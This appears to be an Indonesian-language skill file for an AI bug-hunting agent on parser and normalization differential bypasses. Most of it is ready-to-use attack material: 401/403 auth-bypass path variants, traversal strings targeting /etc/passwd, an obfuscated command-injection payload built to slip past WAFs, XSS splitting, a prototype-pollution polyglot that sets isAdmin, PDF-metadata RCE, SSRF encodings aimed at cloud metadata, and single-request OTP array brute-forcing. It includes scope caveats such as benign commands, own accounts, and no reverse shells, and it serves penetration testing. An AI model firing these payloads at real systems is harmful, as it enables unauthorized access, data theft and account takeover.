---
name: hunt-parser-bypass
description: Parser & normalization differential bypasses — path-segment percent-encoding (/%61pi/ws/kunden), static-extension 401 bypass (?refID=1/.css), Apache /.&./ traversal, command-injection WAF obfuscation (backslash + $IFS + hex + wildcards), email normalization OTP/rate-limit bypass (plus/dots/case/comments), prototype-pollution polyglot, SSRF hostname-vs-IP (packed encodings, nip.io), nginx off-by-slash proxy prefix (/api../), sanitize-before-NFKC/truncation filename bypass, and check-vs-use differentials (HPP, OTP array includes(), startsWith + open redirect). Use at the 401/403 gate, when a WAF blocks a payload, when OTP attempts lock, or when a validator and its consumer parse the same input differently.
---

# HUNT-PARSER-BYPASS — Parser & Normalization Differentials

> **Fase:** Phase 3 (sweep) + gate 401/403 (M12) + Phase 4 (validasi).
> Root cause-nya satu: **filter/WAF/auth-middleware dan backend/router
> mem-parse input yang sama dengan aturan berbeda**. Yang menolak bukan yang
> mengeksekusi.
>
> **Pasangan:** `hunt-checklist` M12 (gate 401/403), `security-arsenal`
> (payload), `hunt-antibot` (WAF), `hunt-nodejs` (prototype pollution),
> `web2-vuln-classes` §9/§19/§23, `input-validation` (normalization axis),
> `credential-attack` (rate limit).

## 0. Tiga keluarga differential

| Keluarga | Yang berbeda | Contoh |
|---|---|---|
| **Path normalization** | auth filter vs router/static handler | `?refID=1/.css`, `/.&./`, `..;/`, `/%61pi/...` |
| **Token/string normalization** | rate limiter vs account lookup | `victim+1@`, `VICTIM@`, `victim(1)@` |
| **Serialization/merge** | validator vs deep-merge | `__proto__` + `constructor.prototype` |
| **Hostname vs IP** | allowlist hostname vs blocklist IP | packed `2130706433` / `017700000001` / `0x7f000001`, `127.0.0.1.nip.io` |
| **Proxy prefix** | `location`/`proxy_pass` reverse proxy vs app | nginx `/api` → `…/auth/` ⇒ `/api../admin` (§6c) |
| **Urutan sanitasi** | filter dijalankan sebelum normalisasi/pemotongan | `..／` + NFKC, `name.js<pad>.jpg` dipotong 20 char (§6d) |
| **Cek vs pakai** | validator baca nilai pertama/tipe A, konsumen baca terakhir/tipe B | `id=33&id=1`, OTP array + `includes()`, `startsWith` + open redirect (§6e) |

Aturan emas: **selalu kirim control request dulu**, simpan status + length +
body. `200` belum tentu HIT; `200 + data berbeda dari baseline` baru HIT.

---

## 1. Static-extension auth bypass (401/403)

Pola nyata (ASP.NET `UserInfo.aspx`):

```http
# Control — route ada, protected
GET /UserInfo.aspx?refID=1 HTTP/1.1
→ 401 Unauthorized

# Bypass — suffix static extension
GET /UserInfo.aspx?refID=1/.css HTTP/1.1
→ 200 OK + mass PII
```

**Mengapa:** auth filter/IAM melihat suffix `.css` dan menganggap request ke
static asset (public), sementara router/backend tetap memproses
`UserInfo.aspx` dan parameter `refID`.

**Varian yang wajib dicoba (bounded, satu per satu):**

```
?refID=1/.css
?refID=1/.js
?refID=1/.ico
?refID=1/.png
?refID=1;.css
?refID=1%2f.css
?refID=1%2e.css
?refID=1%00.css
?refID=1#.css
?refID=1?.css
/path/.css
/path/..;/protected
```

**Verdict:** `200 + data` yang tidak muncul di baseline = **BYPASSED/HIT**.
`200` halaman error/login/status-code bug = bukan bypass — catat sebagai
anomali routing. `401 → 404/405` = peta route, bukan HIT.

---

## 1b. Segment percent-encoding (401 → 200 + PII)

Pola nyata: route **sama** diterima auth filter sebagai satu string, lalu
di-decode oleh router. Filter membandingkan prefix mentah; router memproses
path hasil decode. Satu segmen yang di-encode sudah cukup:

```http
# Control — route ada, protected
GET /api/ws/kunden HTTP/1.1
→ 401 Unauthorized

# Bypass — segmen pertama di-encode
GET /%61pi/ws/kunden HTTP/1.1
→ 200 OK + JSON kunden (PII)
```

Ini **bukan** static-extension (§1) dan **bukan** traversal (§2): tidak ada
suffix/`..`; hanya representasi berbeda dari path yang sama. Filter auth
memakai string mentah, router memakai hasil `decodeURIComponent`.

### Tangga varian (berurutan; berhenti saat 200+data)

| # | Varian | Contoh |
|---|---|---|
| 1 | encode karakter pertama segmen 1 | `/%61pi/ws/kunden` |
| 2 | encode karakter pertama segmen lain | `/api/%77s/kunden`, `/api/ws/%6Bunden` |
| 3 | encode seluruh segmen | `/%61%70%69/ws/kunden` |
| 4 | double-encode | `/%2561pi/ws/kunden` |
| 5 | case per segmen / all-cap | `/Api/ws/kunden`, `/API/WS/KUNDEN` |
| 6 | dot/slash encoding | `/%2e/api/ws/kunden`, `/api%2fws%2fkunden` |
| 7 | overlong UTF-8 slash | `/%C0%AFapi/ws/kunden` |
| 8 | trailing terminator | `/api/ws/kunden%20`, `;%2F`, `%00`, `/.` |

**Kirim path mentah.** `curl` menormalisasi `..`/`//`; gunakan
`curl --path-as-is`, `http.client.putrequest`, atau `diff_probe.py`.
Kalau tool menormalkan, mutasi hilang sebelum sampai server — terlihat
"tidak ada bypass" padahal belum diuji.

### Oracle & bukti

```bash
python3 skills/bughunt-core/scripts/mutate_path.py https://api.example.com/api/ws/kunden --limit 60
python3 skills/bughunt-core/scripts/diff_probe.py https://api.example.com/api/ws/kunden \
  --from-mutate --max 60 --delay 0.3
```

Yang dicari **divergence**, bukan "200" saja: status, Content-Type, panjang,
hash body, dan jumlah indikator PII. `401→404/405` = `MAP` (peta), bukan HIT.
`200` identik dengan soft-404 baseline = `SOFT-404`, bukan HIT.

### Verdict

- `AUTH-BYPASS?` + data/PII berbeda dari control → **HIT**, replay manual,
  lalu nilai dampak (read? write? cross-tenant?).
- `MAP`/404 → route tidak ada; jangan paksa.
- Semua ditolak → `[WALL-xx] FAILED` + `E-<n>`; sweep 40 varian hanya bila ada diferensial.
  Tanpa disposisi ber-evidence statusnya tetap OPEN.
- `AUTH-BLOCKED` = residual, bukan "sudah diuji".

### Catatan WebSocket

Route HTTP di bawah prefix WS (`/api/ws/...`) sering **tidak** melewati
middleware auth yang sama dengan handshake WS. Kalau handshake `wss://`
terblokir, tetap uji **HTTP sibling** dengan path yang sama (`GET`/`POST`),
termasuk varian encoding di atas. Skill `hunt-websocket` §HTTP-sibling.

---

## 2. Path traversal `/.&./` (dot-segment differential)

Pola nyata (Apache 2.4.58):

```http
# Control — traversal klasik diblokir
GET /../../../../../../etc/passwd HTTP/1.1
→ 400 Bad Request

# Bypass — dot-ampersand segment
GET /.&./.&./.&./.&./.&./etc/passwd HTTP/1.1
→ 200 OK + root:x:0:0:...
```

**Mengapa:** sebagian parser memperlakukan `&` sebagai pemisah/segment noise
dan menormalkan `/.&./` menjadi `../`; filter traversal klasik tidak
mengenali bentuk ini. Perlakukan sebagai **empirical bypass**: control →
exploit → simpan bukti, jangan mengklaim mekanisme internal tanpa source.

**Varian lain yang wajib dicoba:**

```
/.&./.&./.&./etc/passwd
/.%26./.%26./etc/passwd
/%2e%26%2e/%2e%26%2e/etc/passwd
..%26/..%26/etc/passwd
....//....//etc/passwd
..;/..;/etc/passwd
..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%255c..%255cwindows%255cwin.ini
%c0%ae%c0%ae%c0%afetc/passwd
```

**Sink yang cocok:** `file`, `filename`, `path`, `page`, `template`, `doc`,
`download`, `preview`, `load`, `src`, `lang`, `theme` (lihat
`web2-vuln-classes` §23).

---

## 3. Command injection — WAF obfuscation

Baseline yang diblokir:

```
?param=cat%20/etc/passwd          → 403 Access Denied
```

Bypass (payload nyata):

```
?param=e\c\h\o$IFS-e$IFS'\x63\x61\x74\x20\x2F\x65\x74\x63\x2F\x70\x61\x73\x73\x77\x64'|/???/\b**\h
→ 200 + root:x:0:0:...
```

**Breakdown:**

| Bagian | Hasil setelah shell parse |
|---|---|
| `e\c\h\o` | `echo` (backslash diabaikan shell) |
| `$IFS-e` | ` -e` (IFS = space/tab/newline) |
| `'\x63\x61\x74\x20\x2F...'` | `cat /etc/passwd` (di-decode oleh `echo -e`) |
| `\|/???/\b**\h` | `\| /bin/bash` (wildcard: `???`→`bin`, `\b**\h`→`bash`) |

Jadi payload setara:

```bash
echo -e 'cat /etc/passwd' | /bin/bash
```

WAF melihat string acak/hex; shell merekonstruksi command asli.

**Varian obfuscation yang wajib dicoba:**

```bash
# Spasi
$IFS
${IFS}
$'\x20'
%09
${PATH:0:1}

# Keyword
c'a't
c"a"t
c\at
/???/c?t
$(printf '\x63\x61\x74')
$'\x63\x61\x74'

# Pipe / eksekusi
|/???/\b**\h
|/bin/bas\h
|sh
`...`
$(...)

# Brace / variable
{cat,/etc/passwd}
${HOME:0:1}
```

**Proof:** gunakan command benign (`id`, `whoami`, `hostname`) atau OOB
(`nslookup UNIQUE.oob`, `curl` ke collaborator). Time-based `sleep 5` hanya
untuk konfirmasi. Jangan pernah `rm`, `mkfs`, fork bomb, atau reverse shell.

**Catatan detection-side (aacle_):** WAF yang baik men-decode berulang sampai
stabil lalu menjalankan signature, dan menandai mixed-encoding/escape
berulang. Ini alasan payload di atas lolos di WAF yang hanya match string
mentah — sekaligus petunjuk bahwa variasi encoding masih layak dicoba.

---

## 3b. XSS payload splitting (token reconstruction)

WAF memblokir **string**, browser mengeksekusi **hasil reassembly**. Pecah
payload menjadi fragmen yang masing-masing terlihat jinak.

| Teknik | Contoh | Aktif saat |
|---|---|---|
| Nested script | `<scr<script>ipt>alert(1)</script>` | filter menghapus `<script>` sekali, parser menggabungkan |
| Event + concat | `<svg onload='jav'+'ascript:alert(1)'>` | filter mencari `javascript:` utuh |
| Entity encoding | `&#106;&#97;&#118;...` | filter tidak men-decode entity sebelum match |
| HTML comment | `<script>/*<script>*/alert(1)//</script>` | filter menghapus tag, comment tidak |
| Dynamic DOM | `<input id=x value="alert(1)"><script>eval(x.value)</script>` | input masuk ke `eval`/`Function` |

**Pola pikir:** daftar token yang diblokir → cari representasi ekuivalen di
konteks eksekusi (HTML parser, JS string, atribut) → pecah/encode/concat.
Jangan berhenti di satu encoding.

**Hex + split `data:` (2026):**

```javascript
a='\x3c'; b='dat';
a+'script src='+b+'a:text/javascript;base64,<B64>'+a+'/script\x3e'
```

Tidak ada string `data:` utuh dan tidak ada `<` literal; browser menyusun
`<script src="data:text/javascript;base64,..."></script>`.

**Validasi:** eksekusi harus terjadi di browser target; screenshot DOM +
console. Payload yang hanya “lolos WAF” tanpa eksekusi = bukan finding.

---

## 4. Email normalization → OTP / rate-limit bypass

Rate limiter menghitung **string mentah**, sedangkan account lookup
menormalkan alamat. Setiap varian bisa memberi kuota percobaan baru untuk
akun yang sama:

```
victim(1)@example.com      # komentar dalam kurung — diabaikan
victim(x9)@example.com     # komentar lain
victim+1@example.com       # plus tag — diabaikan
v.i.c.t.i.m@example.com    # dot — diabaikan (Gmail)
VICTIM@example.com         # case — diabaikan
```

**Prosedur bounded:**

1. Baseline: 3 percobaan salah → akun terkunci / `429`.
2. Tunggu cooldown, lalu coba varian 1–2 dengan OTP salah.
3. Jika varian diterima sebagai percobaan baru (bukan `429`/locked) →
   **rate-limit bypass**.
4. Jangan spam; maksimal beberapa percobaan per varian. Fokus pada bukti
   bahwa counter terpisah, bukan menebak OTP 1 juta kali.

**Perluas ke:** password reset, signup, invite, coupon, SMS OTP (normalisasi
nomor: `+1`, `001`, spasi, dash, leading zero), dan header `X-Forwarded-For`
bila limiter berbasis IP.

**Severity:** rate-limit bypass saja = Medium/High tergantung dampak; jika
bisa brute-force OTP 6 digit tanpa lockout → High/Critical (ATO).

---

## 5. Prototype pollution polyglot (serialization differential)

Payload satu-shot (JSON body):

```json
{
  "__proto__": {
    "path": "/brutepp",
    "brutepp": "brutepp",
    "isAdmin": true,
    "role": "admin"
  },
  "constructor": {
    "prototype": {
      "path": "/brutepp",
      "brutepp": "brutepp",
      "isAdmin": true,
      "role": "admin"
    }
  }
}
```

**Cara membaca hasil (zero false positive):**

| Key | Fungsi |
|---|---|
| `path` | mem-pollute cookie `Path`; response `Set-Cookie: ...; Path=/brutepp` = bukti kuat |
| `brutepp` | junk key; muncul di response/`for..in`/render = pollution confirmed |
| `__proto__` + `constructor.prototype` | dua jalur tulis; filter biasanya hanya memblokir salah satu |
| `isAdmin` / `role` | payoff: endpoint gated yang mengecek plain object berubah dari public → admin |
| `sessions[token]` | jika token tak dikenal dibaca dari plain object, prototype lookup bisa memalsukan session |

**Root:** `merge(config, req.body)` / deep-merge tanpa proteksi
(CVE-2019-7609 Kibana, CVSS 10). Test baseline `/admin` → public, POST
`/profile` payload, lalu `/admin` → panel admin; cek juga `Set-Cookie` dan
`/me`.

**Varian:** query `?__proto__[isAdmin]=true`, `?constructor[prototype][role]=admin`,
`application/x-www-form-urlencoded`, `qs`/`lodash.merge`/`deepmerge`.
Detail chain → `hunt-nodejs` Phase 2–3.

---

## 6. File metadata / parser differential

Developer sering hanya memvalidasi **ekstensi** file upload. Metadata,
description, filename, dan alt-text bisa masuk ke PDF engine/template:

```http
POST /forms/pdfengines/metadata/write HTTP/2
Content-Type: multipart/form-data; boundary=...

--...
Content-Disposition: form-data; name="files"; filename="dark.pdf"
Content-Type: application/pdf
%PDF-1.4
...
--...
Content-Disposition: form-data; name="metadata"

{"Title":"...","n-Title":${PDFVersion};${_=qx(id)}"}
--...
```

Response PDF metadata berisi `uid=1001(...)` = **RCE** (contoh Gotenberg).
Uji juga: EXIF, SVG, DOCX/XLSX XML, filename, description, alt-text,
`Content-Disposition`, dan template PDF header/footer.

**Proof:** error-based (stack trace), blind OOB, atau output di metadata.
Jangan unggah file berbahaya yang bisa dieksekusi user lain; gunakan akun
sendiri dan file minimal.

Detail → `web2-vuln-classes` §9; field metadata → `input-validation`.

---

## 6b. Hostname vs IP allowlist (SSRF)

Filter memblokir string `127.0.0.1` / `localhost` / `169.254.169.254`,
backend tetap fetch URL. Dua differential:

1. **Packed encodings** (Web Security Academy) — satu integer, bukan dotted:
   `2130706433` (decimal), `017700000001` (octal), `0x7f000001` (hex),
   plus `127.1` dan `127.0.0.0`.
2. **Wildcard DNS** (hakluke / nip.io) — `<anything>.<IP>.nip.io` me-resolve
   ke `<IP>`. Hostname terlihat “aman”; resolver dapat loopback/metadata.

```
http://2130706433/
http://017700000001/
http://0x7f000001/
http://127.1/
http://127.0.0.0/
http://127.0.0.1.nip.io/
http://169.254.169.254.nip.io/latest/meta-data/
```

Varian: `sslip.io`, `xip.io`. Control = string terlarang 403/blocked; exploit =
200 + data internal / metadata. Matriks lengkap: `web2-vuln-classes` §4,
`security-arsenal` §SSRF, checklist M5.

## 6c. Reverse proxy prefix (nginx off-by-slash)

`location /api { proxy_pass http://app:3000/auth/; }` — `location` tanpa slash akhir,
`proxy_pass` dengan slash. Bagian setelah `/api` ditempel apa adanya:

```
/api/login     → /auth//login
/apilogin      → /auth/login
/api../report  → /auth/../report → /report   # keluar dari prefix
```

Gunanya: menjangkau route yang di-`deny all`/`allow 127.0.0.1` di `location` lain, atau
route app yang tak terekspos. Varian `alias`: `location /static { alias /var/www/static/; }`
→ `/static../app/config.py`. Sinyal: prefix yang tidak berakhir `/`, respons `/apiX`
berbeda dari 404 global. Control: `/api../<route>` vs `/<route>` langsung (harus 403).
Bukti = konten route terlarang.

Kembaran di app: `path.posix.normalize(req.url)` atau bot yang menempel input ke URL
(`/admin/user/${name}`) → `../message/<name>` membelokkan bot ke view lain.

## 6d. Urutan sanitasi: filter → normalisasi → potong

Filter yang dijalankan **sebelum** transformasi lain bisa dilewati transformasinya:

| Kode | Bypass |
|---|---|
| `name.replace(/\.\.\//g,'').normalize('NFKC')` | `..／x` (U+FF0F fullwidth solidus) → NFKC jadi `../x` |
| cek ekstensi `/\.(jpg\|png)$/` lalu `substring(0,20)` | nama tepat 20 karakter + `.jpg` → ekstensi terpotong (`..／views///index.ejs.jpg` → `../views///index.ejs`) |
| decode sekali di WAF, sekali lagi di app | double-encode |
| `toLowerCase()` setelah cek allowlist | `ADMIN` |

Varian Unicode: `﹒`/`．`, `＼`, `ｓ`. Bukti di target nyata: tulis `poc-<handle>-<ts>.txt` di luar folder upload lalu ambil lagi; jangan timpa template/config milik aplikasi.

## 6e. Cek vs pakai (check/use differential)

| Pola | Uji |
|---|---|
| HTTP Parameter Pollution | `?id=<milikmu>&id=<lain>` — cek kepemilikan memakai yang pertama, query memakai yang terakhir. Juga `id[]=`, body vs query, JSON key duplikat |
| `includes()` / `in` pada nilai yang bisa jadi array | `{"otp":["0000","0001",…,"9999"]}` — satu request berisi semua kandidat; juga `{"role":["user","admin"]}` (OTP: `mfa-bypass` P8) |
| `startsWith`/`indexOf` pada URL | `http://127.0.0.1:1337/` + open redirect di host itu → server mengikuti redirect ke URL attacker (`jku`, webhook, SSRF) |
| Validasi DNS lalu fetch | DNS rebinding (`7f000001.<publicIP-hex>.rbndr.us`), loop sampai TOCTOU kena — detail `hunt-ssrf` §3 |
| Header dipercaya | `Date`, `X-Forwarded-For`, `X-Original-URL` |

Control wajib: nilai tunggal milik sendiri (sukses) dan nilai tunggal milik lain (ditolak);
baru kirim varian ganda. Untuk OTP array, uji di akun sendiri dan nyatakan jumlah kandidat
dalam satu request (bukan brute-force berulang).

## 7. Checklist & verdict

- [ ] Control request + baseline body/len/status.
- [ ] Uji satu keluarga bypass per batch; catat tiap varian.
- [ ] `200 + data` berbeda baseline = **HIT**; `200` error/login = status-code bug; `401→404/405` = peta.
- [ ] OTP: bounded, akun sendiri, bukti counter terpisah — bukan brute-force massal.
- [ ] Command injection: command benign/OOB; no destructive payload.
- [ ] Prototype pollution: bukti `path` cookie + junk key + endpoint gated.
- [ ] Catat di `PROBES.md` (M12/BTF) dan `INJECTION-MAP.md`.
- [ ] Simpan request/response + timestamp; redaksi PII.

## 8. Sumber

- A_Wa3r, WAF evasion with backslashes + `$IFS` + hex + wildcards, X,
  2026-11-20 — <https://x.com/A_Wa3r/status/2123600884080980257>
- aacle_, “WAF evasion with weird chars” (detection-side normalization), X,
  2026-11-19 — <https://x.com/aacle_/status/2123409665841418568>
- Intigriti, “OTP verification locked after 3 attempts?” (email
  normalization), X, 2026-11-19 —
  <https://x.com/intigriti/status/2123357627925094670>
- taylorjacqhawk, static-extension 401 bypass `?refID=1/.css`, X, 2026-11-18 —
  <https://x.com/taylorjacqhawk/status/2122884620316475827>
- SirBagoza, `/.&./` path traversal, X, 2026-11-18 —
  <https://x.com/SirBagoza/status/2122866976183710164>
- BRuteLogic, Server-Side Prototype Pollution Polyglot, X, 2026-11-17 —
  <https://x.com/BRuteLogic/status/2122692483754979435>
- darkshadow2bd, RCE via PDF metadata, X, 2026-11-16 —
  <https://x.com/darkshadow2bd/status/2122229634125426943>
- Web Security Academy (@WebSecAcademy), SSRF localhost encodings, X,
  2026-11-07 — <https://x.com/WebSecAcademy/status/2119162980579344420>
- Luke Stephens (@hakluke), nip.io SSRF wildcard DNS, X, 2026-11-06 —
  <https://x.com/hakluke/status/2118664555114951019>
- Ringkasan lengkap + gambar: `../bughunt-core/resources/field-tips-2026-11.md`
- MushroomWasp, write-up CTF <https://mushroom.cat/> (§6c–6e) — `field-tips-2026-12.md` §10
